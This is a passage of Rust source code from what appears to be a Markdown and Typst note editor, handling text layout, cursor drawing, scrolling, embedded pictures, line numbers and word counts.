        // lines that are wholly in view, not how many rows of text would
        // fit, since a wrapped line or a picture takes several.
        let foot = self.pane.lift + self.body_height + 0.5;
        let mut whole: Vec<(usize, f32)> = Vec::new();
        for run in self.pane.body.layout_runs() {
            let end = run.line_top + run.line_height;
            match (self.line_of(run.line_i), whole.last_mut()) {
                (Some(line), Some((last, to))) if *last == line => *to = end,
                (Some(line), _) => whole.push((line, end)),
                // (A row under a line goes with that line.)
                (None, Some((_, to))) => *to = end,
                (None, None) => {}
            }
        }
        let in_view = whole.iter().take_while(|(_, to)| *to <= foot).count();
        editor.set_view(self.pane.top_line, in_view.clamp(1, rows.max(1)));

        let (left, top) = (self.pane.body_left, self.text_top());
        // (A pane that has not got the keys is drawn at rest, whatever its
        // note was in the middle of when it was last typed in.)
        let visual = keys && matches!(editor.mode(), Mode::Visual | Mode::VisualLine);

        // A faint band on the cursor's line, where the keys are.
        if keys
            && !visual
            && let Some(caret) = caret
        {
            // (Not so far to the left as the line's number is.)
            let margin = (8.0 * self.scale).round();
            // All of the line, where it is on several rows.
            let row = self.row_of(cursor_line);
            let rows_of_it = (self.pane.body.layout_runs()).filter(|run| Some(run.line_i) == row);
            let (from, to) =
                rows_of_it.fold((caret.top, caret.top + caret.height), |(from, to), run| {
                    (
                        from.min(run.line_top),
                        to.max(run.line_top + run.line_height),
                    )
                });
            self.quads.push(Quad {
                x: left - margin,
                y: top + from,
                w: self.pane.text_width + 2.0 * margin,
                h: to - from,
                color: self.theme.current_line,
            });
        }

        self.decorate();
        self.place_pages(showing.path, keys);

        // What floats over the note: suggestions for what is being typed.
        // (The picture of a piece being edited does not float: it has room
        // of its own, made when the text was laid out.)
        if keys {
            let floats = !shared.covered && editor.prompt().is_none();
            self.layout_completion(fonts, shared.completion.filter(|_| floats), editor);
        }

        // Misspelled words are marked, but not the one still being typed.
        if let Some(speller) = shared.spelling.filter(|_| !typst_note) {
            let typing = match keys {
                true => {
                    let row = self.row_of(cursor_line).unwrap_or(0);
                    (editor.mode() == Mode::Insert).then_some((row, cursor_byte))
                }
                // (In the other pane the line is as it reads, not as it
                // is written: the same place in it.)
                false => showing.typing.and_then(|(line, column)| {
                    let row = self.row_of(line)?;
                    Some((row, self.display_byte(row, column)))
                }),
            };
            self.mark_spelling(speller, typing);
        }
        self.mark_problems(showing.problems, typst_note.then_some(showing.path));
        self.mark_others(showing.others);
        if keys {
            self.layout_preview(fonts, editor, showing.path, shared.below);
        }

        let last_shown = self.pane.top_line + self.pane.lines.len().saturating_sub(1);
        for (start, end) in editor.highlights(self.pane.top_line, last_shown) {
            self.range_quads(editor.rope(), start, end, self.theme.search_match, false);
        }
        if let Some((start, end)) = editor.selection().filter(|_| keys) {
            self.range_quads(editor.rope(), start, end, self.theme.selection, true);
        }
        // (The boxes of tasks are over what is selected, not hidden by it.)
        self.quads.append(&mut self.late_quads);

        self.pane.cursor_glyph = None;
        // The pane without the keys has a hollow cursor, to say where it
        // is in its note without saying that what is typed goes there.
        if let (false, Some(caret)) = (keys, caret) {
            let wide = caret.glyph_width.unwrap_or(ADVANCE_EM * self.font_px());
            let (x, y) = (left + caret.x, top + caret.top + caret.height * 0.1);
            let tall = (caret.height * 0.8).round();
            let line = self.scale.round().max(1.0);
            let color = self.theme.cursor;
            let edge = |x: f32, y: f32, w: f32, h: f32| Quad { x, y, w, h, color };
            self.quads.extend([
                edge(x, y, wide, line),
                edge(x, y + tall - line, wide, line),
                edge(x, y, line, tall),
                edge(x + wide - line, y, line, tall),
            ]);
        }
        // (While the keys are an agent's, the note has no cursor to show.)
        if let Some(caret) = caret
            && keys
            && editor.prompt().is_none()
            && !shared.covered
            && !shared.elsewhere
        {
            let block = editor.mode() != Mode::Insert;
            // Typing over what is there has a line under the character
            // that the next one typed takes the place of, as in Neovim.
            let under_line = editor.replacing();
            let width = match (block || under_line, caret.glyph_width) {
                (true, Some(width)) => width,
                (true, None) => ADVANCE_EM * self.font_px(),
                (false, _) => (2.0 * self.scale).round(),
            };
            // Under a block, the character is set again in the colour of
            // text, whatever colour it was: as it was in every other way.
            let under = self.row_of(cursor_line).and_then(|row| {
                let line = self.pane.body.lines.get(row)?;
                let c = line.text().get(cursor_byte..)?.chars().next()?;
                (block && !c.is_whitespace()).then(|| {
                    let attrs = line.attrs_list().get_span(cursor_byte);
                    (c, AttrsOwned::new(&attrs.color(to_color(self.theme.text))))
                })
            });
            if let Some((c, attrs)) = under {
                let metrics = Metrics::new(self.font_px(), self.line_px());
                let one = BufferLine::new(
                    c.to_string(),
                    LineEnding::Lf,
                    AttrsList::new(&attrs.as_attrs()),
                    Shaping::Advanced,
                );
                let mut buffer = Buffer::new(fonts, metrics);
                set_body_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![one]);
                let base = buffer.layout_runs().next().map(|run| run.line_y);
                if let Some(base) = base {
                    let at = Placed {
                        x: left + caret.x,
                        y: top + caret.baseline - base,
                        clip: self.body_clip(),
                    };
                    self.pane.cursor_glyph = Some((buffer, at));
                }
            }
            let (down, tall) = match under_line {
                true => (0.8, (caret.height * 0.1).max(2.0 * self.scale)),
                false => (0.1, caret.height * 0.8),
            };
            self.quads.push(Quad {
                x: left + caret.x,
                y: top + caret.top + caret.height * down,
                w: width,
                h: tall.round(),
                color: if block {
                    self.theme.cursor
                } else {
                    self.theme.accent
                },
            });
            self.typing_at = Some(Typing {
                x: left + caret.x,
                y: top + caret.top,
                tall: caret.height,
                font_px: self.font_px(),
            });
        }

        // Where this pane's first line is, to find it by if the note
        // changes under a pane that has not got the keys.
        let rope = editor.rope();
        let first = line_start(rope, self.pane.top_line.min(last_line));
        self.pane.held = editor.anchor(first).map(|first| (editor.revision(), first));
    }

    /// What an input method is composing, where it will be typed: over
    /// whatever is there, since it is not in the text yet.
    fn layout_preedit(&mut self, fonts: &mut FontSystem) {
        self.ime_quads.clear();
        self.ime_text.clear();
        let Some(at) = self.typing_at.filter(|_| !self.preedit.is_empty()) else {
            return;
        };
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(at.font_px, at.tall);
        let text = self.preedit.clone();
        let spans = [(0..text.len(), self.theme.text)];
        let mut buffer = Buffer::new(fonts, metrics);
        let line = styled_line(text, &attrs, &spans);
        set_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![line]);
        let wide = buffer.layout_runs().next().map_or(0.0, |run| run.line_w);
        // (All of it in the window, however near the edge it is typed.)
        let x = at.x.min(self.width - wide).max(0.0).round();
        let edge = (2.0 * self.scale).round();
        self.ime_quads.push(Quad {
            x: x - edge,
            y: at.y,
            w: wide + 2.0 * edge,
            h: at.tall,
            color: self.theme.panel_selected,
        });
        // A line under it marks it as not yet typed.
        self.ime_quads.push(Quad {
            x,
            y: at.y + at.tall - edge,
            w: wide,
            h: self.scale.round().max(1.0),
            color: self.theme.accent,
        });
        let clip = [0.0, 0.0, self.width, self.height];
        self.ime_text.push((buffer, Placed { x, y: at.y, clip }));
    }

    /// Lay the note's text out from the line the view starts at.
    fn build(&mut self, fonts: &mut FontSystem, editor: &Editor, shown: Shown<'_>) {
        let Shown {
            rows,
            path,
            rendered,
            outputs,
        } = shown;
        self.build_body(fonts, editor, rows, path, rendered, outputs);
    }

    /// Where each row of the body starts, down from the first.
    fn row_tops(&self) -> Vec<f32> {
        let mut tops: Vec<f32> = Vec::new();
        for run in self.pane.body.layout_runs() {
            if run.line_i >= tops.len() {
                tops.resize(run.line_i + 1, run.line_top);
            }
        }
        tops
    }

    /// Move the view by so many pixels: down the note if more than nothing,
    /// up it if less, and no further than the note goes. Returns how far it
    /// moved.
    fn shift(&mut self, fonts: &mut FontSystem, editor: &Editor, shown: Shown<'_>, by: f32) -> f32 {
        let last = editor.rope().len_lines() - 1;
        self.pane.lift += by;
        // What could not be moved, there being no more note.
        let mut short = 0.0;
        for _ in 0..last + 8 {
            if self.pane.lift < 0.0 {
                if self.pane.top_line == 0 {
                    short = self.pane.lift;
                    self.pane.lift = 0.0;
                    break;
                }
                // Lay out from a screenful further up, to know how tall
                // the lines above are.
                let was = self.pane.top_line;
                self.pane.top_line = was.saturating_sub(shown.rows.max(1));
                self.build(fonts, editor, shown);
                let tops = self.row_tops();
                match self.row_of(was).and_then(|row| tops.get(row)) {
                    Some(down) => self.pane.lift += down,
                    None => {
                        self.pane.lift = 0.0;
                        break;
                    }
                }
                continue;
            }
            self.build(fonts, editor, shown);
            // The lines that are wholly above the top of the view now are
            // passed.
            let tops = self.row_tops();
            let (mut passed, mut height) = (0, 0.0);
            while self.pane.top_line + passed < last {
                let next = self.row_of(self.pane.top_line + passed + 1);
                let Some(next) = next.and_then(|row| tops.get(row)) else {
                    break;
                };
                if *next > self.pane.lift + 0.01 {
                    break;
                }
                (passed, height) = (passed + 1, *next);
            }
            if passed > 0 {
                self.pane.top_line += passed;
                self.pane.lift -= height;
                continue;
            }
            // The last line is not scrolled past: but where it is taller
            // than the window (a long paragraph with nothing after it), the
            // view goes down it as far as its end.
            if self.pane.top_line >= last {
                let runs = self.pane.body.layout_runs();
                let foot = runs
                    .map(|run| run.line_top + run.line_height)
                    .fold(0.0, f32::max);
                let most = (foot - self.body_height).max(0.0);
                if self.pane.lift > most {
                    short = self.pane.lift - most;
                    self.pane.lift = most;
                }
            }
            break;
        }
        self.pane.lift = self.pane.lift.max(0.0).round();
        by - short
    }

    /// How far the view has to move, in pixels down the note, for the
    /// cursor to be in it: nothing if it is. If the cursor is in a piece
    /// whose picture is under it, far enough for the picture too, where
    /// there is room for both. Nothing can be said (`None`) if the cursor's
    /// line is not among those laid out, or near them.
    fn out_of_view(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        shown: Shown<'_>,
        cursor_line: usize,
        cursor_byte: usize,
    ) -> Option<f32> {
        if cursor_line < self.pane.top_line {
            // Above: lay out from the cursor's line, to see how far up
            // from here it is.
            let was = self.pane.top_line;
            if was - cursor_line > shown.rows {
                return None;
            }
            self.pane.top_line = cursor_line;
            self.build(fonts, editor, shown);
            let caret = self.caret(0, cursor_byte).map(|caret| caret.top);
            let tops = self.row_tops();
            let here = self.row_of(was).and_then(|row| tops.get(row)).copied();
            self.pane.top_line = was;
            return Some(caret? - (here? + self.pane.lift));
        }
        self.build(fonts, editor, shown);
        let caret = self
            .row_of(cursor_line)
            .and_then(|row| self.caret(row, cursor_byte))?;
        if caret.top < self.pane.lift {
            return Some(caret.top - self.pane.lift);
        }
        let mut foot = caret.top + caret.height;
        if let Some(room) = &self.pane.room {
            let rows = self
                .pane
                .body
                .layout_runs()
                .filter(|run| run.line_i == room.row);
            let under = rows.map(|run| run.line_top + run.line_height);
            foot = under.fold(foot, f32::max);
        }
        // (Never so far that the cursor's own row goes off the top.)
        let over = foot - (self.pane.lift + self.body_height);
        Some(over.min(caret.top - self.pane.lift).max(0.0))
    }

    /// After the wheel has moved the view: keep the cursor on a line that
    /// is wholly in it. Where there is no such line (one row is taller
    /// than the window), the cursor is left, and the view with it.
    fn take_cursor_along(&mut self, fonts: &mut FontSystem, editor: &mut Editor, shown: Shown<'_>) {
        self.build(fonts, editor, shown);
        let (top, foot) = (
            self.pane.lift - 0.5,
            self.pane.lift + self.body_height + 0.5,
        );
        // Each line of the note laid out, from the top of its first row to
        // the foot of its last.
        let mut spans: Vec<(usize, f32, f32)> = Vec::new();
        for run in self.pane.body.layout_runs() {
            let end = run.line_top + run.line_height;
            let Some(line) = self.line_of(run.line_i) else {
                // A row that is not a line of the note goes with the line
                // it is under: the picture of the piece the cursor is in,
                // which the view is held to as it is to the cursor's line,
                // so that a line whose picture is out of sight is not one
                // the cursor can be left on.
                if let Some((_, _, foot)) = spans.last_mut() {
                    *foot = end;
                }
                continue;
            };
            match spans.last_mut() {
                Some((last, _, foot)) if *last == line => *foot = end,
                _ => spans.push((line, run.line_top, end)),
            }
        }
        let mut inside = spans
            .iter()
            .filter(|(_, from, to)| *from >= top && *to <= foot)
            .map(|(line, ..)| *line);
        match (inside.next(), inside.next_back()) {
            (Some(first), last) => {
                editor.keep_cursor_in_lines(first, last.unwrap_or(first));
                self.pane.adrift = None;
            }
            (None, _) => self.pane.adrift = Some((editor.cursor(), editor.revision())),
        }
    }

    /// The row of the body that a line of the note is on.
    fn row_of(&self, line: usize) -> Option<usize> {
        let mut row = line.checked_sub(self.pane.top_line)?;
        for extra in &self.pane.extras {
            if *extra > row {
                break;
            }
            row += 1;
        }
        Some(row)
    }

    /// The line of the note that a row of the body shows: none for a row
    /// that is not a line of the note (the room made under a piece being
    /// edited, what code printed that is only shown).
    fn line_of(&self, row: usize) -> Option<usize> {
        if self.pane.extras.binary_search(&row).is_ok() {
            return None;
        }
        let before = self
            .pane
            .extras
            .iter()
            .filter(|extra| **extra < row)
            .count();
        Some(self.pane.top_line + row - before)
    }

    /// The row of a line of the note, for a row of the body that may be one
    /// that is not: such a row belongs to the line it is under.
    fn line_row(&self, row: usize) -> Option<usize> {
        (0..=row).rev().find(|row| self.line_of(*row).is_some())
    }

    /// Fill `body` with the document lines that may be visible.
    ///
    /// Markdown is shown rendered, except on the line being edited, which is
    /// shown as written so that what is typed is what is there. A piece the
    /// cursor is in (math, a picture, a block of Typst) is shown as written
    /// too, with its picture in a row of its own just under it.
    fn build_body(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        rows: usize,
        path: &str,
        rendered: bool,
        (outputs, outputs_version): (&[Output], u64),
    ) {
        let rope = editor.rope();
        let total = rope.len_lines();
        self.pane.top_line = self.pane.top_line.min(total - 1);
        let typst_note = path.ends_with(".typ");
        let rendered = rendered && !typst_note;
        let (cursor_line, cursor_col) = editor.line_col();
        let first = self.pane.top_line;
        let line_text = |line: usize| {
            rope.slice(line_start(rope, line)..line_end(rope, line))
                .to_string()
        };
        // Moving along a line changes what is shown only where the line has
        // something the cursor can go into.
        let here = line_text(cursor_line);
        let inline = (here.contains('$') || here.contains("![")).then_some(cursor_col);
        let key = BodyKey {
            path: path.to_owned(),
            revision: editor.revision(),
            top_line: self.pane.top_line,
            rows,
            width: self.pane.text_width as u32,
            scale: (self.scale * 100.0) as u32,
            rendered,
            inline,
            left: self.pane.body_left as u32,
            cursor_line,
            math: self.pane.math,
            numbers: self.numbers,
            pictures: self.renderer.generation(),
            outputs: outputs_version,
            pages: self.pages_version,
        };
        if self.pane.body_key.as_ref() == Some(&key) {
            return;
        }

        // What block the first visible line is in (a code block, the front
        // matter) depends on every line above it.
        let block = match &self.pane.block_at_top {
            Some((cached_path, revision, top, block))
                if cached_path == path && *revision == key.revision && *top == first =>
            {
                *block
            }
            _ => {
                let mut block = Block::default();
                (0..first).for_each(|line| markdown::skip_line(&line_text(line), &mut block));
                self.pane.block_at_top = Some((path.to_owned(), key.revision, first, block));
                block
            }
        };

        let (font_px, line_px) = (self.font_px(), self.line_px());
        let (ascent, descent) = self.text_edges(fonts);
        let (shown_lines, under_cursor) = if typst_note {
            let last = (first + rows + 2).min(total);
            (
                (first..last)
                    .map(|line| typst_line(&line_text(line)))
                    .collect(),
                None,
            )
        } else {
            // A piece has a picture once the renderer has made one; in a
            // line of text it takes as many characters as it is wide.
            let cell = self.advance_em * font_px;
            let pictures = |typeset: &Typeset| {
                let picture = self.picture_of(typeset)?;
                Some((picture.width as f32 / cell).ceil().max(1.0) as usize)
            };
            let mut last = (first + rows + 2).min(total);
            loop {
                let shown = markdown::render(&markdown::Request {
                    line: &line_text,
                    total,
                    lines: first..last,
                    block,
                    rendered,
                    editing: (cursor_line, cursor_line),
                    cursor: (cursor_line, cursor_col),
                    pictures: &pictures,
                    columns: Some(((self.pane.text_width / cell).floor() as usize).max(12)),
                });
                // Lines folded away into a picture take no room, so more
                // lines fit than the height suggests.
                let folded = shown
                    .lines
                    .iter()
                    .filter(|line| line.kind == LineKind::Collapsed)
                    .count();
                let wanted = (first + rows + 2 + folded).min(total);
                if wanted <= last {
                    break (shown.lines, shown.under_cursor);
                }
                last = wanted;
            }
        };

        // One buffer line per document line, built directly, so that every
        // document line (an empty last one included) has a row to draw the
        // cursor on.
        let family = self.font.clone();
        let attrs = Attrs::new().family(Family::Name(&family));
        let advance = self.advance_em;
        let mut lines: Vec<markdown::Line> = shown_lines;
        let mut buffer_lines = Vec::with_capacity(lines.len() + 1);
        for (offset, shown) in lines.iter_mut().enumerate() {
            let line = first + offset;
            let hide = rendered && line != cursor_line;
            let scale = match shown.kind {
                LineKind::Heading(1) => 1.7,
                LineKind::Heading(2) => 1.4,
                LineKind::Heading(3) => 1.2,
                LineKind::Heading(_) => 1.08,
                _ => 1.0,
            };
            // The fences of front matter take little room once rendered.
            let squeezed = hide && shown.kind == LineKind::FrontFence;
            if squeezed {
                shown.text = " ".to_owned();
                shown.spans.clear();
                shown.map = Some(vec![0]);
            }
            let mut metrics = match (squeezed, scale > 1.0) {
                (true, _) => Some(Metrics::new(2.0, (line_px * 0.3).round())),
                (false, true) => Some(Metrics::new(
                    snapped(font_px * scale, advance),
                    (font_px * scale * 1.5).round(),
                )),
                (false, false) => None,
            };
            match shown.kind {
                // A line folded into the picture above it.
                LineKind::Collapsed => metrics = Some(Metrics::new(1.0, 1.0)),
                // The picture's line is as tall as the picture, less what
                // the folded lines after it add.
                LineKind::Picture { collapsed } => {
                    let picture = shown
                        .embeds
                        .first()
                        .and_then(|embed| self.picture_of(&embed.piece));
                    let height = picture.map_or(line_px, |picture| picture.height as f32);
                    let room = height + (line_px * 0.6).round() - collapsed as f32;
                    metrics = Some(Metrics::new(font_px, room.max(1.0)));
                }
                // Math within the line may stand taller than the text.
                _ => {
                    let (above, below) = (ascent * scale, descent * scale);
                    let mut over = 0.0f32;
                    for embed in shown.embeds.iter().filter(|embed| embed.shown.is_some()) {
                        if let Some(picture) = self.picture_of(&embed.piece) {
                            let height = picture.height as f32;
                            let baseline =
                                picture.baseline.unwrap_or((height + above - below) / 2.0);
                            over = over.max(baseline - above).max(height - baseline - below);
                        }
                    }
                    let natural = metrics.map_or(line_px, |metrics| metrics.line_height);
                    let needed = (above + below + 2.0 * over + 2.0 * self.scale).ceil();
                    if needed > natural {
                        metrics = Some(Metrics::new(snapped(font_px * scale, advance), needed));
                    }
                }
            }

            let base = match metrics {
                Some(metrics) => attrs.clone().metrics(metrics),
                None => attrs.clone(),
            };
            let mut styles = AttrsList::new(&base);
            for span in &shown.spans {
                let mut style = base
                    .clone()
                    .color(to_color(self.theme.tone(span.style.tone)));
                if span.style.bold {
                    style = style.weight(Weight::BOLD);
                }
                if span.style.italic {
                    style = style.style(Style::Italic);
                }
                styles.add_span(span.range.clone(), &style);
            }
            // In a table, a character that is counted as two columns wide is
            // set at the size at which it is two columns wide. The
            // characters of Chinese, Japanese and Korean, and the pictures
            // that are characters, come from other typefaces, which make
            // them as wide as they please: a row with any in it was out of
            // line with the rows above and below.
            let table = shown.kind == LineKind::Table;
            if table {
                let two = 2.0 * advance * font_px * scale;
                let line_height = metrics.map_or(line_px, |metrics| metrics.line_height);
                let doubles: Vec<(usize, char)> = (shown.text.char_indices())
                    .filter(|(_, c)| markdown::columns_of(*c) == 2)
                    .collect();
                for (at, c) in doubles {
                    let wide = self.wide_of(fonts, c);
                    if wide <= 0.0 {
                        continue;
                    }
                    let was = AttrsOwned::new(&styles.get_span(at));
                    let fitted = Metrics::new(two / wide, line_height);
                    styles.add_span(at..at + c.len_utf8(), &was.as_attrs().metrics(fitted));
                }
            }
            // The room left for a picture within the line is a whole number
            // of characters; narrow the last of them so that it is exactly
            // as wide as the picture. (Not in a table, where the room is
            // part of a column, and columns are whole characters wide.)
            //
            // The room is written as spaces, and a line may be broken at any
            // space: half a picture's room at the end of one row and half
            // at the start of the next. So it is laid out as letters that
            // are not seen, which are kept together as a word is, and go
            // on to the next row whole when there is not room for them.
            let mut text = shown.text.clone();
            if !matches!(shown.kind, LineKind::Picture { .. }) {
                let cell = advance * font_px * scale;
                let line_height = metrics.map_or(line_px, |metrics| metrics.line_height);
                let unseen = base.clone().color(glyphon::Color::rgba(0, 0, 0, 0));
                let space = '\u{a0}'.len_utf8();
                for embed in &shown.embeds {
                    let Some(room) = &embed.shown else {
                        continue;
                    };
                    let spaces = room.len() / space;
                    if text.get(room.clone()) == Some("\u{a0}".repeat(spaces).as_str()) {
                        text.replace_range(room.clone(), &ROOM.to_string().repeat(spaces));
                        styles.add_span(room.clone(), &unseen);
                    }
                    let Some(picture) = self.picture_of(&embed.piece) else {
                        continue;
                    };
                    let rest = picture.width as f32 - (spaces as f32 - 1.0) * cell;
                    if rest > 0.0 && rest < cell && !table {
                        let narrow =
                            Metrics::new((font_px * scale * rest / cell).max(0.5), line_height);
                        let last = unseen.clone().metrics(narrow);
                        styles.add_span(room.end - space..room.end, &last);
                    }
                }
            }
            buffer_lines.push(BufferLine::new(
                text,
                LineEnding::Lf,
                styles,
                Shaping::Advanced,
            ));
        }

        // Rows that are not lines of the note, each lot with the row it
        // goes in before, and whether it is the room; and the page of
        // output that the last of them is the room of, if it is of one.
        type Added = (usize, bool, Vec<Row>, Option<(String, u64)>);
        let mut added: Vec<Added> = Vec::new();

        // What code printed that is only shown goes under its block.
        for output in outputs {
            let under = output.after.checked_sub(first);
            let Some(under) = under.filter(|row| *row < lines.len()) else {
                continue;
            };
            let printed: Vec<&str> = output.text.lines().collect();
            let kept = match printed.len() > SHOWN_ROWS {
                true => SHOWN_ROWS - 1,
                false => printed.len(),
            };
            let more = (printed.len() > kept).then(|| {
                let more = printed.len() - kept;
                format!("\u{2026} {more} more lines")
            });
            let ink = to_color(self.theme.tone(Tone::Quote));
            let mut under_block = Vec::new();
            let texts = printed[..kept].iter().map(|text| (*text).to_owned());
            for text in texts.chain(more) {
                let text = if text.is_empty() {
                    " ".to_owned()
                } else {
                    text
                };
                let styles = AttrsList::new(&attrs.clone().color(ink));
                let buffer =
                    BufferLine::new(text.clone(), LineEnding::Lf, styles, Shaping::Advanced);
                under_block.push((printed_line(text), buffer));
            }
            for picture in &output.pictures {
                let piece = Typeset::Image(picture.clone());
                let height = self
                    .picture_of(&piece)
                    .map_or(line_px, |picture| picture.height as f32);
                let tall = Metrics::new(font_px, height + (line_px * 0.6).round());
                let styles = AttrsList::new(&attrs.clone().metrics(tall));
                let buffer = BufferLine::new(" ", LineEnding::Lf, styles, Shaping::Advanced);
                under_block.push((picture_line(piece), buffer));
            }
            // A page of what it showed is under all that, in a room as
            // tall as the page has said it is: what shows the page puts it
            // there, and it is not drawn here.
            if let Some((page, _)) = &output.page {
                let said = self.page_heights.get(&(page.clone(), self.pane.side));
                let room = web::room_height(said.copied(), self.scale, self.body_height, line_px);
                let tall = Metrics::new(1.0, room + 2.0 * self.page_gap());
                let styles = AttrsList::new(&attrs.clone().metrics(tall));
                let buffer = BufferLine::new(" ", LineEnding::Lf, styles, Shaping::Advanced);
                under_block.push((room_line(), buffer));
            }
            added.push((under + 1, false, under_block, output.page.clone()));
        }

        // The piece the cursor is in is shown as written, so its picture
        // gets a row of its own right under it: in the flow of the text,
        // where it covers nothing.
        self.pane.room = None;
        if let Some((typeset, first_line, last_line)) = under_cursor
            && let Some(above) = last_line
                .checked_sub(first)
                .filter(|row| *row < lines.len())
        {
            // Which piece this is, for showing its last picture while the
            // next is being made: typing in it changes what it says, not
            // where it starts.
            // (The cursor's own line may be above the view, where the view
            // has been taken down past it and the end of the piece has not
            // yet gone too.)
            let starts = cursor_line
                .checked_sub(first)
                .and_then(|row| lines.get(row))
                .and_then(|line| {
                    let holds = |embed: &&markdown::Embed| {
                        (embed.source.start..=embed.source.end).contains(&cursor_col)
                    };
                    line.embeds.iter().find(holds)
                })
                .map_or(usize::MAX, |embed| embed.source.start);
            let which = (path.to_owned(), first_line, starts);
            let inner = (8.0 * self.scale).round();
            let (picture, why) = match self.renderer.piece(&self.piece(&typeset), &self.look()) {
                Some(Outcome::Picture(picture)) => {
                    self.pane.last_preview = Some((which, picture.clone()));
                    (Some(picture), None)
                }
                Some(Outcome::Failed(why)) => (None, Some((why.to_string(), self.theme.warning))),
                // (Waiting for a package is not something wrong with it.)
                Some(Outcome::Fetching(package)) => {
                    (None, Some((fetching(&package), self.theme.dim)))
                }
                None => {
                    let last = self
                        .pane
                        .last_preview
                        .as_ref()
                        .filter(|(of, _)| *of == which);
                    (last.map(|(_, picture)| picture.clone()), None)
                }
            };
            let message = why.map(|(why, ink)| {
                let small = Metrics::new(self.small_px(), self.small_line_px());
                let spans = [(0..why.len(), ink)];
                let mut buffer = Buffer::new(fonts, small);
                let width = Some(self.pane.text_width - 2.0 * inner);
                let line = styled_line(why, &attrs, &spans);
                set_lines(
                    &mut buffer,
                    fonts,
                    small,
                    width,
                    Wrap::WordOrGlyph,
                    vec![line],
                );
                // Placed when the row it is in has been.
                (
                    buffer,
                    Placed {
                        x: 0.0,
                        y: 0.0,
                        clip: [0.0; 4],
                    },
                )
            });
            let content = match (&picture, &message) {
                (Some(picture), _) => Some(picture.height as f32),
                (None, Some((buffer, _))) => {
                    Some(buffer.layout_runs().map(|run| run.line_height).sum())
                }
                (None, None) => None,
            };
            if let Some(content) = content {
                let height = (content + 2.0 * inner + (line_px * 0.4).round()).ceil();
                let row = above + 1;
                let styles = AttrsList::new(&attrs.clone().metrics(Metrics::new(1.0, height)));
                let blank = BufferLine::new(" ", LineEnding::Lf, styles, Shaping::Advanced);
                added.push((row, true, vec![(room_line(), blank)], None));
                let centred = matches!(typeset, Typeset::Display(_));
                self.pane.room = Some(Room {
                    row,
                    picture,
                    message,
                    centred,
                });
            }
        }

        // Put what was added in among the lines, noting which rows they
        // come to be.
        self.pane.extras.clear();
        self.pane.pages.clear();
        if !added.is_empty() {
            added.sort_by_key(|(before, room, ..)| (*before, !*room));
            let rows_added = added.iter().map(|(_, _, rows, _)| rows.len());
            let count = lines.len() + rows_added.sum::<usize>();
            let mut all_lines = Vec::with_capacity(count);
            let mut all_buffers = Vec::with_capacity(count);
            let mut added = added.into_iter().peekable();
            let originals = lines.into_iter().zip(buffer_lines).map(Some).chain([None]);
            for (index, original) in originals.enumerate() {
                while let Some((_, is_room, rows, page)) =
                    added.next_if(|(before, ..)| *before <= index)
                {
                    if let (true, Some(room)) = (is_room, self.pane.room.as_mut()) {
                        room.row = all_lines.len();
                    }
                    for (line, buffer) in rows {
                        self.pane.extras.push(all_lines.len());
                        all_lines.push(line);
                        all_buffers.push(buffer);
                    }
                    // (The room of a page is the last of its block's rows.)
                    if let Some((page, run)) = page {
                        self.pane.pages.push((all_lines.len() - 1, page, run));
                    }
                }
                if let Some((line, buffer)) = original {
                    all_lines.push(line);
                    all_buffers.push(buffer);
                }
            }
            lines = all_lines;
            buffer_lines = all_buffers;
        }
        self.pane.lines = lines;

        let metrics = Metrics::new(font_px, line_px);
        set_body_lines(
            &mut self.pane.body,
            fonts,
            metrics,
            Some(self.pane.text_width),
            Wrap::WordOrGlyph,
            buffer_lines,
        );
        self.number_lines(fonts, written_lines(rope), cursor_line, (ascent, descent));
        self.pane.body_key = Some(key);
    }

    /// Lay out the numbers of the lines in `body`, each beside the first row
    /// of its line. `written` is how many lines the note has.
    fn number_lines(
        &mut self,
        fonts: &mut FontSystem,
        written: usize,
        cursor_line: usize,
        edges: (f32, f32),
    ) {
        self.pane.gutter.clear();
        if self.numbers == Numbers::Off {
            return;
        }
        let small_px = self.number_px();
        let small_line = (small_px * 1.4).round();
        // Where a number's baseline is below its top, to set it on the
        // baseline of the text it numbers.
        let shrink = small_px / self.font_px();
        let (ascent, descent) = (edges.0 * shrink, edges.1 * shrink);
        let baseline = (small_line - ascent - descent) / 2.0 + ascent;

        let mut numbers = Vec::new();
        let mut done = None;
        for run in self.pane.body.layout_runs() {
            if done == Some(run.line_i) {
                continue;
            }
            done = Some(run.line_i);
            let (Some(shown), Some(line)) =
                (self.pane.lines.get(run.line_i), self.line_of(run.line_i))
            else {
                continue;
            };
            // Lines folded away have no number of their own; nor has the
            // empty line after the note's last line break, which is
            // somewhere to type and not a line of the note.
            let folded = shown.kind == LineKind::Collapsed
                || (shown.kind == LineKind::FrontFence && shown.map.is_some());
            if folded || line >= written {
                continue;
            }
            let here = line == cursor_line;
            let text = match self.numbers {
                Numbers::Relative if !here => line.abs_diff(cursor_line).to_string(),
                _ => (line + 1).to_string(),
            };
            // A line with nothing on it has no letters to say where its
            // baseline is, and is given it half-way down: its number goes
            // where the baseline of text on the line would be.
            let line_y = match run.glyphs.is_empty() {
                true => run.line_top + (run.line_height - (edges.0 + edges.1)) / 2.0 + edges.0,
                false => run.line_y,
            };
            let top = match shown.kind {
                LineKind::Picture { .. } => run.line_top + (self.line_px() - small_line) / 2.0,
                _ => line_y - baseline,
            };
            numbers.push((text, here, top));
        }

        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(small_px, small_line);
        let cell = ADVANCE_EM * small_px;
        for (text, here, top) in numbers {
            let color = if here {
                self.theme.text
            } else {
                self.theme.dim
            };
            let width = text.len() as f32 * cell;
            let spans = [(0..text.len(), color)];
            let mut buffer = Buffer::new(fonts, metrics);
            let line = styled_line(text, &attrs, &spans);
            set_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![line]);
            // Right-aligned, a little to the left of the text.
            self.pane
                .gutter
                .push((buffer, (cell * 1.5).round() + width, top.round()));
        }
    }

    /// How many words the note has.
    fn word_count(&mut self, editor: &Editor, path: &str) -> usize {
        let revision = editor.revision();
        if let Some((counted, at, words)) = &self.counted
            && counted == path
            && *at == revision
        {
            return *words;
        }
        let (mut words, mut inside) = (0, false);
        for c in editor.rope().chars() {
            let part = !c.is_whitespace();
            words += usize::from(part && !inside);
            inside = part;
        }
        self.counted = Some((path.to_owned(), revision, words));
        words
    }

    /// The things drawn around rendered text: code backgrounds, the bar
